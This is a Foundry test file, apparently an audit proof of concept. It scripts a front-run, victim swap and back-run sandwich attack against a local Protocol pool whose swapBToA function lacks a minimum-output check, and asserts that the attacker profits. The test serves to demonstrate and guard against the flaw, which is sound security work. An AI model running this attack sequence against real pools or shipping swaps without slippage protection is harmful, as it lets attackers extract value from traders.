// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 amt) external returns (bool) { allowance[msg.sender][s] = amt; return true; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true; }
    function transferFrom(address f, address to, uint256 amt) external returns (bool) { allowance[f][msg.sender] -= amt; balanceOf[f] -= amt; balanceOf[to] += amt; return true; }
}

contract ResidualTest is Test {
    function test_sandwichSwapBToA() public {
        MockToken A = new MockToken();
        MockToken B = new MockToken();
        Protocol p = new Protocol(address(A), address(B), 1000, 1000);
        A.mint(address(p), 1000);
        B.mint(address(p), 1000);

        address attacker = address(0xA77);
        address victim = address(0x71C);
        B.mint(attacker, 300);
        B.mint(victim, 100);
        uint256 startB = B.balanceOf(attacker);

        // front-run: buy A with B, moving the pool against the victim
        vm.startPrank(attacker);
        B.approve(address(p), 300);
        uint256 aGot = p.swapBToA(300);
        vm.stopPrank();

        // victim swaps 100 B with no slippage floor available at all
        vm.startPrank(victim);
        B.approve(address(p), 100);
        uint256 vOut = p.swapBToA(100);
        vm.stopPrank();

        // back-run: sell the A back for B
        vm.startPrank(attacker);
        A.approve(address(p), aGot);
        p.swapAToB(aGot, 0);
        vm.stopPrank();

        emit log_named_uint("attacker start B", startB);
        emit log_named_uint("attacker end B  ", B.balanceOf(attacker));
        emit log_named_uint("victim A out    ", vOut);
        assertGt(B.balanceOf(attacker), startB, "swapBToA has no minOut: sandwich profits");
    }
}
